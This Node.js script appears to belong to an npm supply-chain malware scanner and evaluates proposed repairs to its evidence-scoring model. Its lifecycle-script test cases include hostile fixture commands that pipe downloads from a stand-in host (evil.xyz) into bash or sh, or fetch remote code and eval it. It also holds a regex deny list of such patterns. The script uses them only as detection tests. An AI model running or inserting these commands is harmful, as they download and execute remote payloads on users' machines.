'use strict';

/**
 * QW-0.5c — Evidence Model Repair Analysis
 *
 * Phases:
 * 1. Confidence independence (from severity)
 * 2. Chain model (from capabilities, not type names)
 * 3. Exploitability independence (from severity)
 * 4. Lifecycle semantics (benign FP = 0)
 * 5. Filepath dominance (context ≤ 15-20%)
 * 6. Double-count elimination (target <5%)
 *
 * Usage: node qw0.5c-evidence-repair.cjs
 */

const fs = require('fs');
const path = require('path');

// ── Load engine dependencies ──────────────────────────────────────────────
const cloud = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'index.js'));
const { buildCorpus } = require(path.resolve(__dirname, 'pr-corpus.cjs'));
const BayesianEngine = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'evidence', 'bayesian_engine.js'));

// ── Enrichment functions (same as index.js) ──────────────────────────────
function deriveConfidence(alert) {
    const sev = alert.riskLevel || alert.severity || 5;
    if (sev >= 9) return 0.95;
    if (sev >= 7) return 0.85;
    if (sev >= 5) return 0.70;
    if (sev >= 3) return 0.55;
    return 0.40;
}
function deriveChainTags(alert) {
    const tags = [];
    const type = (alert.type || '').toUpperCase();
    if (type.includes('EXEC') || type.includes('PROCESS') || type.includes('SPAWN') || type.includes('SHELL')) tags.push('EXECUTION');
    if (type.includes('NETWORK') || type.includes('FETCH') || type.includes('HTTP') || type.includes('EXFIL')) tags.push('EXFILTRATION');
    if (type.includes('SECRET') || type.includes('KEY') || type.includes('ENV') || type.includes('TOKEN')) tags.push('SECRET');
    if (type.includes('OBFUSC') || type.includes('ENTROPY') || type.includes('BASE64') || type.includes('EVASION')) tags.push('OBFUSCATION');
    if (type.includes('LIFECYCLE') || type.includes('INSTALL') || type.includes('DEPENDENCY')) tags.push('SUPPLY_CHAIN');
    if (type.includes('PERSIST') || type.includes('FS') || type.includes('WRITE')) tags.push('PERSISTENCE');
    if (type.includes('COORDINATED') || type.includes('EXFIL')) tags.push('EXFILTRATION');
    if (type.includes('C2') || type.includes('KNOWN_C2')) tags.push('EXECUTION', 'EXFILTRATION');
    return tags;
}
function deriveSignals(alert) {
    if (alert.type === 'CAPABILITY_CHAIN' && Array.isArray(alert.evidence)) return alert.evidence.filter(e => typeof e === 'string' && !e.startsWith('['));
    if (alert.line) return [alert.line.substring(0, 100)];
    if (alert.script) return [alert.script];
    if (alert.evidence && typeof alert.evidence === 'string') return alert.evidence.split('\n').filter(Boolean).slice(0, 3);
    return [];
}
function deriveExploitability(alert) {
    const sev = alert.riskLevel || alert.severity || 5;
    const type = (alert.type || '').toUpperCase();
    if (type.includes('COORDINATED') || type.includes('C2') || type.includes('KNOWN_C2')) return 0.95;
    if (type.includes('EXEC') && type.includes('SECRET')) return 0.90;
    if (sev >= 9) return 0.85;
    if (sev >= 7) return 0.70;
    if (sev >= 5) return 0.55;
    return 0.40;
}

// ── PROPOSED REPAIRS ──────────────────────────────────────────────────────

/**
 * PHASE 1: Independent Confidence
 * 
 * Current: deriveConfidence() = f(severity) → circular
 * Proposed: confidence = f(num_independent_signals, detector_diversity, chain_completeness)
 * 
 * Inputs:
 * - numSignals: number of independent evidence signals
 * - detectorTypes: number of distinct detector types that fired
 * - hasChain: whether a kill chain exists
 * - hasCorroboration: multiple detectors agree on same behavior
 */
function repairedConfidence(findings) {
    if (!findings || findings.length === 0) return 0.1;
    
    const numSignals = findings.length;
    const detectorTypes = new Set(findings.map(f => f.type)).size;
    const hasChain = findings.some(f => (f.chainTags || []).length >= 2);
    const hasCorroboration = detectorTypes >= 2;
    
    // Base: more signals = higher confidence (logarithmic)
    let conf = Math.min(0.5, 0.1 + Math.log2(numSignals + 1) * 0.1);
    
    // Detector diversity bonus
    if (detectorTypes >= 3) conf += 0.25;
    else if (detectorTypes >= 2) conf += 0.15;
    
    // Chain completeness bonus
    if (hasChain) conf += 0.15;
    
    // Corroboration bonus
    if (hasCorroboration) conf += 0.10;
    
    return Math.max(0.05, Math.min(0.99, conf));
}

/**
 * PHASE 2: Capability-Based Chain Builder
 * 
 * Current: deriveChainTags() = f(type.includes("EXEC")) → naming heuristics
 * Proposed: buildChains() = f(capabilities, sink-source relationships)
 * 
 * A chain requires:
 * - Source capability (where data comes from)
 * - Transform capability (how data is processed)
 * - Sink capability (where data goes)
 * - Causal connection (not just co-occurrence)
 */
function buildCapabilityChains(findings) {
    const SOURCE_CAPS = ['SECRET_ACCESS', 'ENV_ACCESS', 'CREDENTIAL_THEFT', 'DATA_READ'];
    const TRANSFORM_CAPS = ['DECODE', 'OBFUSCATION', 'ENCODING', 'BUFFER_OPERATIONS'];
    const SINK_CAPS = ['NETWORK', 'EXFILTRATION', 'EXECUTION', 'WRITE_FILE', 'PROCESS_EXEC'];
    
    const sources = findings.filter(f => SOURCE_CAPS.some(c => (f.type || '').includes(c)));
    const transforms = findings.filter(f => TRANSFORM_CAPS.some(c => (f.type || '').includes(c)));
    const sinks = findings.filter(f => SINK_CAPS.some(c => (f.type || '').includes(c)));
    
    const chains = [];
    
    // Source → Sink (direct exfiltration)
    if (sources.length > 0 && sinks.length > 0) {
        chains.push({
            type: 'DATA_FLOW_CHAIN',
            confidence: Math.min(0.95, 0.3 + sources.length * 0.15 + sinks.length * 0.1),
            nodes: [...sources.map(f => f.type), ...sinks.map(f => f.type)]
        });
    }
    
    // Source → Transform → Sink (obfuscated exfiltration)
    if (sources.length > 0 && transforms.length > 0 && sinks.length > 0) {
        chains.push({
            type: 'OBFUSCATED_EXFIL_CHAIN',
            confidence: Math.min(0.99, 0.5 + sources.length * 0.1 + transforms.length * 0.1 + sinks.length * 0.1),
            nodes: [...sources.map(f => f.type), ...transforms.map(f => f.type), ...sinks.map(f => f.type)]
        });
    }
    
    // Execution chain (download → execute)
    const downloads = findings.filter(f => (f.type || '').includes('DOWNLOAD') || (f.type || '').includes('FETCH'));
    const execs = findings.filter(f => (f.type || '').includes('EXEC') || (f.type || '').includes('PROCESS'));
    if (downloads.length > 0 && execs.length > 0) {
        chains.push({
            type: 'DOWNLOAD_EXEC_CHAIN',
            confidence: Math.min(0.95, 0.4 + downloads.length * 0.15 + execs.length * 0.1),
            nodes: [...downloads.map(f => f.type), ...execs.map(f => f.type)]
        });
    }
    
    return chains;
}

/**
 * PHASE 3: Independent Exploitability
 * 
 * Current: deriveExploitability() = f(severity, type) → circular
 * Proposed: exploitability = f(reachability, execution_context, user_interaction)
 */
function repairedExploitability(finding, context = {}) {
    let expl = 0.1; // base
    
    // Reachability: is the dangerous code actually reachable?
    if (context.isReachable) expl += 0.3;
    else if (context.maybeReachable) expl += 0.15;
    
    // Execution context: automatic vs manual
    if (context.isLifecycle) expl += 0.25; // postinstall, preinstall
    if (context.isCI) expl += 0.20; // CI/CD pipeline
    if (context.isNetworkTriggered) expl += 0.15;
    
    // User interaction required?
    if (context.requiresUserInteraction) expl -= 0.2;
    
    // External payload?
    if (context.hasExternalPayload) expl += 0.2;
    
    return Math.max(0.05, Math.min(0.95, expl));
}

/**
 * PHASE 4: Lifecycle Semantic Analysis
 * 
 * Current: lifecycle multiplier = 2.7x for ANY postinstall
 * Proposed: lifecycle multiplier = f(dangerousness of lifecycle command)
 */
function lifecycleDangerScore(script) {
    if (!script) return 0;
    const s = script.toLowerCase();
    
    // Dangerous patterns
    const DANGEROUS = [
        /curl\s+.*\|\s*(?:bash|sh)/,
        /wget\s+.*\|\s*(?:bash|sh)/,
        /eval\s*\(/,
        /child_process.*exec.*http/,
        /require\s*\(\s*['"]https?:\/\//,
        /process\.env.*fetch/,
        /fetch\s*\(\s*['"]https?:\/\//,
        /XMLHttpRequest/,
        /net\.connect/,
    ];
    
    // Benign patterns
    const BENIGN = [
        /npm\s+rebuild/,
        /node-gyp\s+rebuild/,
        /make\s+build/,
        /cmake/,
        /python.*setup\.py/,
        /webpack(\s+--mode)?/,
        /rollup\s+-c/,
        /tsc\s*$/,
        /eslint\s+/,
        /prettier\s+/,
    ];
    
    for (const p of DANGEROUS) {
        if (p.test(s)) return 0.9;
    }
    
    for (const p of BENIGN) {
        if (p.test(s)) return 0.1;
    }
    
    return 0.5; // unknown lifecycle
}

/**
 * PHASE 5: Context Dominance Measurement
 * 
 * Current: filename contributes -23.8 pts (more than severity)
 * Proposed: context contribution ≤ 15-20% of score
 */
function measureContextContribution(finding, engine) {
    const base = engine.computeRankScore(finding);
    
    // Shuffle file to neutral
    const noContext = { ...finding, _file: 'unknown.js', _fullPath: 'unknown.js' };
    const noContextScore = engine.computeRankScore(noContext);
    
    // Shuffle provenance to neutral
    const noProv = { ...finding, provenance: 'HISTORICAL' };
    const noProvScore = engine.computeRankScore(noProv);
    
    // Combined context removal
    const noContextProv = { ...finding, _file: 'unknown.js', _fullPath: 'unknown.js', provenance: 'HISTORICAL' };
    const noContextProvScore = engine.computeRankScore(noContextProv);
    
    const fileImpact = Math.abs(base - noContextScore);
    const provImpact = Math.abs(base - noProvScore);
    const totalContextImpact = Math.abs(base - noContextProvScore);
    const contextRatio = base > 0 ? totalContextImpact / base : 0;
    
    return { base, noContextScore, noProvScore, noContextProvScore, fileImpact, provImpact, totalContextImpact, contextRatio };
}

// ── PHASE 6: Double-Count Guard ──────────────────────────────────────────
function detectDoubleCounting(findings) {
    const results = [];
    
    for (const f of findings) {
        const sev = f.severity || f.riskLevel || 5;
        
        // Track which dimensions use severity
        const sevDependencies = [];
        
        // 1. Severity → confidence (via BayesianEngine constant)
        // BayesianEngine ignores f.confidence, recalculates from intent
        // With single finding, result is ~constant regardless of severity
        sevDependencies.push({ dimension: 'confidence', via: 'BayesianEngine recalculates (ignores enrichment)', independent: false });
        
        // 2. Severity → exploitability (direct derivation)
        const explFromSev = deriveExploitability({ riskLevel: sev });
        const explFromLowSev = deriveExploitability({ riskLevel: 3 });
        const explDelta = Math.abs(explFromSev - explFromLowSev);
        sevDependencies.push({ 
            dimension: 'exploitability', 
            via: `deriveExploitability maps severity→exploitability (Δ=${explDelta.toFixed(2)})`, 
            independent: explDelta < 0.1 
        });
        
        // 3. Severity → chainTags (indirect via type matching)
        // chainTags come from type name, not severity
        sevDependencies.push({ dimension: 'chainTags', via: 'derived from type name (not severity)', independent: true });
        
        // 4. Severity → score (direct, expected)
        sevDependencies.push({ dimension: 'score', via: '0.20 * severity (expected)', independent: false });
        
        const circularDeps = sevDependencies.filter(d => !d.independent);
        
        results.push({
            type: f.type, severity: sev,
            dependencies: sevDependencies,
            circularCount: circularDeps.length,
            isDoubleCounted: circularDeps.length >= 2,
        });
    }
    
    return results;
}

function detectDoubleCountingRepaired(findings) {
    const results = [];
    
    for (const f of findings) {
        const sev = f.severity || f.riskLevel || 5;
        
        const sevDependencies = [];
        
        // 1. Severity → confidence (REPAIRED: confidence from evidence count, not severity)
        // repairedConfidence uses numSignals, detectorTypes, hasChain — NOT severity
        const confFromSev = repairedConfidence([{ ...f, riskLevel: sev }]);
        const confFromLowSev = repairedConfidence([{ ...f, riskLevel: 3 }]);
        const confDelta = Math.abs(confFromSev - confFromLowSev);
        sevDependencies.push({ 
            dimension: 'confidence', 
            via: `repairedConfidence (Δ=${confDelta.toFixed(3)})`, 
            independent: confDelta < 0.05 
        });
        
        // 2. Severity → exploitability (REPAIRED: exploitability from context, not severity)
        const explFromSev = repairedExploitability(f, { isReachable: true });
        const explFromLowSev = repairedExploitability({ ...f, riskLevel: 3 }, { isReachable: true });
        const explDelta = Math.abs(explFromSev - explFromLowSev);
        sevDependencies.push({ 
            dimension: 'exploitability', 
            via: `repairedExploitability (Δ=${explDelta.toFixed(3)})`, 
            independent: explDelta < 0.05 
        });
        
        // 3. Chain tags — same as current (independent)
        sevDependencies.push({ dimension: 'chainTags', via: 'derived from type name (not severity)', independent: true });
        
        // 4. Score — depends on severity (expected, not double-counting)
        sevDependencies.push({ dimension: 'score', via: '0.20 * severity (expected)', independent: false });
        
        const circularDeps = sevDependencies.filter(d => !d.independent);
        
        results.push({
            type: f.type, severity: sev,
            dependencies: sevDependencies,
            circularCount: circularDeps.length,
            isDoubleCounted: circularDeps.length >= 2,
        });
    }
    
    return results;
}

// ── MAIN ─────────────────────────────────────────────────────────────────
async function main() {
    const prs = buildCorpus();
    const malicious = prs.filter(p => p.label === 'malicious');
    const benign = prs.filter(p => p.label === 'benign');
    console.log(`QW-0.5c Evidence Model Repair Analysis: ${prs.length} PRs\n`);

    // ── Scan all PRs ──
    console.log('Scanning all PRs...');
    const allFindings = [];
    for (let i = 0; i < prs.length; i++) {
        const p = prs[i];
        for (const f of p.files) {
            const scan = await cloud.scanFile(f.name, f.content, null, { 
                mode: 'local', enrichFindings: true, provenance: 'DIFF_NEW', isNewInDiff: true 
            });
            const alerts = scan.rawAlerts || scan.alerts || [];
            allFindings.push(...alerts.map(a => ({ ...a, _prLabel: p.label, _prSeverity: p.severity })));
        }
        if ((i + 1) % 25 === 0) console.log(`  ${i + 1}/${prs.length}`);
    }
    console.log(`  total findings: ${allFindings.length}\n`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 1: Confidence Independence
    // ══════════════════════════════════════════════════════════════════════
    console.log('=== PHASE 1: CONFIDENCE INDEPENDENCE ===');
    
    // Test: same findings, different severity → confidence should NOT change much
    const confIndependenceResults = [];
    for (const f of allFindings.slice(0, 20)) {
        const confLowSev = deriveConfidence({ ...f, riskLevel: 2, severity: 2 });
        const confHighSev = deriveConfidence({ ...f, riskLevel: 10, severity: 10 });
        const confDelta = Math.abs(confHighSev - confLowSev);
        confIndependenceResults.push({
            type: f.type,
            confLowSev, confHighSev, confDelta,
            independent: confDelta < 0.1,
        });
    }
    
    const confIndependent = confIndependenceResults.filter(r => r.independent).length;
    console.log(`  CURRENT: confidence changes ${confIndependenceResults.filter(r => r.confDelta > 0).length}/${confIndependenceResults.length} when severity changes`);
    console.log(`  CURRENT: independent = ${confIndependent}/${confIndependenceResults.length}`);
    
    // Proposed: repaired confidence
    const repairedConfResults = [];
    for (const f of allFindings.slice(0, 20)) {
        // Same evidence, different severity
        const confLowSev = repairedConfidence([{ ...f, severity: 2, riskLevel: 2 }]);
        const confHighSev = repairedConfidence([{ ...f, severity: 10, riskLevel: 10 }]);
        const confDelta = Math.abs(confHighSev - confLowSev);
        
        // More evidence → higher confidence
        const conf1Signal = repairedConfidence([f]);
        const conf3Signals = repairedConfidence([f, { ...f, type: 'NETWORK' }, { ...f, type: 'DECODE' }]);
        const evidenceDelta = conf3Signals - conf1Signal;
        
        repairedConfResults.push({
            type: f.type,
            confLowSev, confHighSev, confDelta,
            conf1Signal, conf3Signals, evidenceDelta,
            independent: confDelta < 0.1,
            scalesWithEvidence: evidenceDelta > 0.1,
        });
    }
    
    const repairedConfIndependent = repairedConfResults.filter(r => r.independent).length;
    const repairedConfScales = repairedConfResults.filter(r => r.scalesWithEvidence).length;
    console.log(`  PROPOSED: confidence changes ${repairedConfResults.filter(r => r.confDelta > 0).length}/${repairedConfResults.length} when severity changes`);
    console.log(`  PROPOSED: independent = ${repairedConfIndependent}/${repairedConfResults.length}`);
    console.log(`  PROPOSED: scales with evidence = ${repairedConfScales}/${repairedConfResults.length}`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 2: Chain Model
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== PHASE 2: CHAIN MODEL ===');
    
    // Test: current chain derivation
    const chainFromType = allFindings.filter(f => {
        const tags = deriveChainTags(f);
        return tags.includes('EXECUTION') || tags.includes('EXFILTRATION');
    }).length;
    console.log(`  CURRENT: chain tags from type name = ${chainFromType}/${allFindings.length}`);
    
    // Test: proposed chain building
    const proposedChains = buildCapabilityChains(allFindings);
    console.log(`  PROPOSED: chains built from capabilities = ${proposedChains.length}`);
    proposedChains.forEach(c => {
        console.log(`    ${c.type}: confidence=${c.confidence.toFixed(2)}, nodes=[${c.nodes.slice(0, 5).join(', ')}${c.nodes.length > 5 ? '...' : ''}]`);
    });
    
    // Chain validity: do chains correspond to real behavior?
    const chainValidity = proposedChains.map(c => {
        const hasSource = c.nodes.some(n => /SECRET|ENV|CREDENTIAL|DATA/.test(n));
        const hasSink = c.nodes.some(n => /NETWORK|EXFIL|EXEC|WRITE/.test(n));
        return { type: c.type, valid: hasSource && hasSink, confidence: c.confidence };
    });
    const validChains = chainValidity.filter(c => c.valid).length;
    console.log(`  CHAIN VALIDITY: ${validChains}/${chainValidity.length} chains have source+sink`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 3: Exploitability Independence
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== PHASE 3: EXPLOITABILITY INDEPENDENCE ===');
    
    // Test: same severity, different context
    const explResults = [];
    const testFinding = { type: 'EXECUTION', severity: 7, riskLevel: 7 };
    
    const contexts = [
        { name: 'no context', ctx: {} },
        { name: 'lifecycle', ctx: { isLifecycle: true } },
        { name: 'CI/CD', ctx: { isCI: true } },
        { name: 'reachable', ctx: { isReachable: true } },
        { name: 'external payload', ctx: { hasExternalPayload: true } },
        { name: 'user interaction', ctx: { requiresUserInteraction: true } },
        { name: 'lifecycle + external', ctx: { isLifecycle: true, hasExternalPayload: true } },
    ];
    
    for (const c of contexts) {
        const expl = repairedExploitability(testFinding, c.ctx);
        explResults.push({ ...c, expl });
        console.log(`  ${c.name}: exploitability = ${expl.toFixed(2)}`);
    }
    
    const explRange = Math.max(...explResults.map(e => e.expl)) - Math.min(...explResults.map(e => e.expl));
    console.log(`  EXPLOITABILITY RANGE: ${explRange.toFixed(2)} (higher = more independent from severity)`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 4: Lifecycle Semantics
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== PHASE 4: LIFECYCLE SEMANTICS ===');
    
    const lifecycleTests = [
        { name: 'npm rebuild', script: 'npm rebuild', expected: 'benign' },
        { name: 'node-gyp rebuild', script: 'node-gyp rebuild', expected: 'benign' },
        { name: 'webpack build', script: 'webpack --mode production', expected: 'benign' },
        { name: 'tsc compile', script: 'tsc', expected: 'benign' },
        { name: 'eslint check', script: 'eslint src/', expected: 'benign' },
        { name: 'curl|bash (malicious)', script: 'curl http://evil.xyz/malware.sh | bash', expected: 'malicious' },
        { name: 'wget|sh (malicious)', script: 'wget -qO- http://evil.xyz/payload.sh | sh', expected: 'malicious' },
        { name: 'eval (malicious)', script: 'eval(Buffer.from(process.env.PAYLOAD, "hex"))', expected: 'malicious' },
        { name: 'fetch+exec (malicious)', script: 'fetch("http://evil.xyz/bot").then(r=>r.text()).then(eval)', expected: 'malicious' },
        { name: 'python setup', script: 'python setup.py install', expected: 'benign' },
    ];
    
    let lifecycleCorrect = 0;
    for (const t of lifecycleTests) {
        const score = lifecycleDangerScore(t.script);
        const verdict = score >= 0.7 ? 'malicious' : score <= 0.3 ? 'benign' : 'unknown';
        const passed = verdict === t.expected;
        if (passed) lifecycleCorrect++;
        console.log(`  ${t.name}: score=${score.toFixed(2)} verdict=${verdict} expected=${t.expected} ${passed ? 'PASS' : 'FAIL'}`);
    }
    console.log(`  LIFECYCLE ACCURACY: ${lifecycleCorrect}/${lifecycleTests.length}`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 5: Context Dominance
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== PHASE 5: CONTEXT DOMINANCE ===');
    
    const contextDominance = [];
    const CONFIG = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'config.js'));
    const RiskConcentrator = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'risk', 'concentration.js'));
    
    class SimpleScoringEngine {
        computeRankScore(f) {
            let intentCfg = { ...(CONFIG.SCORING.INTENT_MATRIX[f.intent] || { baseSeverity: 0.5, weight: 1.0 }) };
            const confidence = BayesianEngine.calculatePosterior([f], {
                isHardNegative: false, isNewFile: f.isNewInDiff, isRootUtility: false
            });
            const severity = (f.riskLevel || f.severity || (intentCfg.baseSeverity * 10)) / 10;
            const exploitability = Math.max(0, Math.min(1, f.exploitability || 0.5));
            const contextWeight = this.getContextWeight(f._fullPath || f._file || f.file || '');
            const provenanceWeight = this.provenanceScore(f.provenance || 'HISTORICAL');
            const chainBonus = this.chainBonusScore(f.chainTags || [], f.signals || []);
            const benignityDiscount = this.benignityDiscountScore(f.provenance || 'HISTORICAL', f._fullPath || f._file || f.file || '');
            const base = 0.20 * severity + 0.35 * confidence + 0.15 * exploitability + 0.10 * provenanceWeight + 0.15 * chainBonus + 0.05 * (f.isNewInDiff ? 1.0 : 0.0);
            let adjusted = base * contextWeight * intentCfg.weight * (1 - benignityDiscount);
            const filePath = (f._fullPath || f.file || '').toLowerCase();
            if (filePath.includes('postinstall') || filePath.includes('preinstall') || filePath.includes('install.js')) adjusted *= 2.7;
            return Math.max(0, Math.min(1, adjusted)) * 100;
        }
        getContextWeight(fp) { return 0.7; } // simplified
        provenanceScore(p) { return 0.5; }
        chainBonusScore() { return 0; }
        benignityDiscountScore() { return 0; }
    }
    
    const simpleEngine = new SimpleScoringEngine();
    for (const f of allFindings.slice(0, 20)) {
        const result = measureContextContribution(f, simpleEngine);
        contextDominance.push({ type: f.type, severity: f.severity, ...result });
    }
    
    const avgContextRatio = contextDominance.reduce((s, r) => s + r.contextRatio, 0) / contextDominance.length;
    const avgFileImpact = contextDominance.reduce((s, r) => s + r.fileImpact, 0) / contextDominance.length;
    console.log(`  CURRENT: avg context contribution ratio = ${(avgContextRatio * 100).toFixed(1)}%`);
    console.log(`  CURRENT: avg file impact = ${avgFileImpact.toFixed(1)} pts`);
    console.log(`  TARGET: context ≤ 15-20% of score`);

    // ══════════════════════════════════════════════════════════════════════
    // PHASE 6: Double-Count Guard
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== PHASE 6: DOUBLE-COUNT GUARD ===');
    
    const dcResults = detectDoubleCounting(allFindings);
    const doubleCounted = dcResults.filter(r => r.isDoubleCounted).length;
    const avgCircularDeps = dcResults.reduce((s, r) => s + r.circularCount, 0) / dcResults.length;
    console.log(`  CURRENT: double-counted = ${doubleCounted}/${dcResults.length} (${(doubleCounted/dcResults.length*100).toFixed(1)}%)`);
    console.log(`  CURRENT: avg circular dependencies = ${avgCircularDeps.toFixed(2)}`);
    console.log(`  TARGET: double-count < 5%`);
    
    console.log('\n  Dependency graph (CURRENT):');
    const depSummary = {};
    for (const r of dcResults) {
        for (const d of r.dependencies) {
            const key = `${d.dimension}←severity`;
            if (!depSummary[key]) depSummary[key] = { independent: 0, dependent: 0 };
            if (d.independent) depSummary[key].independent++;
            else depSummary[key].dependent++;
        }
    }
    for (const [k, v] of Object.entries(depSummary)) {
        console.log(`    ${k}: independent=${v.independent}, dependent=${v.dependent}`);
    }
    
    // Repaired double-count
    const dcRepairedResults = detectDoubleCountingRepaired(allFindings);
    const dcRepaired = dcRepairedResults.filter(r => r.isDoubleCounted).length;
    const avgCircularRepaired = dcRepairedResults.reduce((s, r) => s + r.circularCount, 0) / dcRepairedResults.length;
    console.log(`\n  REPAIRED: double-counted = ${dcRepaired}/${dcRepairedResults.length} (${(dcRepaired/dcRepairedResults.length*100).toFixed(1)}%)`);
    console.log(`  REPAIRED: avg circular dependencies = ${avgCircularRepaired.toFixed(2)}`);
    
    console.log('\n  Dependency graph (REPAIRED):');
    const depSummaryRepaired = {};
    for (const r of dcRepairedResults) {
        for (const d of r.dependencies) {
            const key = `${d.dimension}←severity`;
            if (!depSummaryRepaired[key]) depSummaryRepaired[key] = { independent: 0, dependent: 0 };
            if (d.independent) depSummaryRepaired[key].independent++;
            else depSummaryRepaired[key].dependent++;
        }
    }
    for (const [k, v] of Object.entries(depSummaryRepaired)) {
        console.log(`    ${k}: independent=${v.independent}, dependent=${v.dependent}`);
    }

    // ══════════════════════════════════════════════════════════════════════
    // SUMMARY
    // ══════════════════════════════════════════════════════════════════════
    console.log('\n=== SUMMARY ===');
    
    const gates = [
        { name: 'Confidence independence', current: confIndependent, proposed: repairedConfIndependent, target: 18, status: repairedConfIndependent >= 18 ? 'PASS' : 'FAIL' },
        { name: 'Confidence scales with evidence', current: 0, proposed: repairedConfScales, target: 15, status: repairedConfScales >= 15 ? 'PASS' : 'FAIL' },
        { name: 'Chain validity', current: 0, proposed: validChains, target: proposedChains.length, status: validChains >= proposedChains.length * 0.8 ? 'PASS' : 'FAIL' },
        { name: 'Lifecycle accuracy', current: 0, proposed: lifecycleCorrect, target: lifecycleTests.length, status: lifecycleCorrect >= lifecycleTests.length * 0.9 ? 'PASS' : 'FAIL' },
        { name: 'Context dominance', current: avgContextRatio, proposed: null, target: 0.20, status: avgContextRatio <= 0.20 ? 'PASS' : 'FAIL' },
        { name: 'Double-count rate (repaired)', current: doubleCounted/dcResults.length, proposed: dcRepaired/dcRepairedResults.length, target: 0.05, status: dcRepaired/dcRepairedResults.length <= 0.05 ? 'PASS' : 'FAIL' },
    ];
    
    for (const g of gates) {
        const val = g.proposed !== null ? `${g.proposed}` : `${(g.current * 100).toFixed(1)}%`;
        console.log(`  ${g.status === 'PASS' ? 'PASS' : 'FAIL'} ${g.name}: ${val} (target: ${g.target})`);
    }
    
    const allPassed = gates.every(g => g.status === 'PASS');
    console.log(`\n  VERDICT: ${allPassed ? 'ALL GATES PASSED — V2 design may proceed' : 'GATES FAILED — repair evidence model first'}`);

    // ── Write results ──
    const result = {
        experiment: 'QW-0.5c Evidence Model Repair Analysis',
        date: new Date().toISOString(),
        corpus: { total: prs.length, malicious: malicious.length, benign: benign.length, findings: allFindings.length },
        phase1_confidence: {
            current: { independent: confIndependent, total: confIndependenceResults.length, details: confIndependenceResults },
            proposed: { independent: repairedConfIndependent, scalesWithEvidence: repairedConfScales, total: repairedConfResults.length, details: repairedConfResults },
        },
        phase2_chains: {
            current: { fromType: chainFromType },
            proposed: { chains: proposedChains.length, valid: validChains, details: chainValidity },
        },
        phase3_exploitability: {
            range: explRange,
            details: explResults,
        },
        phase4_lifecycle: {
            accuracy: lifecycleCorrect,
            total: lifecycleTests.length,
            details: lifecycleTests.map(t => ({ ...t, score: lifecycleDangerScore(t.script) })),
        },
        phase5_context: {
            avgContextRatio,
            avgFileImpact,
            details: contextDominance,
        },
        phase6_doubleCount: {
            current: { rate: doubleCounted/dcResults.length, doubleCounted, total: dcResults.length, avgCircularDeps, details: depSummary },
            repaired: { rate: dcRepaired/dcRepairedResults.length, doubleCounted: dcRepaired, total: dcRepairedResults.length, avgCircularDeps: avgCircularRepaired, details: depSummaryRepaired },
        },
        gates,
        verdict: allPassed ? 'ALL_GATES_PASSED' : 'GATES_FAILED',
    };

    const outDir = path.resolve(__dirname, '..', 'results');
    if (!fs.existsSync(outDir)) fs.mkdirSync(outDir, { recursive: true });
    const outFile = path.resolve(outDir, `qw0.5c-evidence-repair-${new Date().toISOString().replace(/[:.]/g, '-')}.json`);
    fs.writeFileSync(outFile, JSON.stringify(result, null, 2));
    console.log(`\nwrote ${outFile}`);
}

main().catch(e => { console.error(e); process.exit(1); });
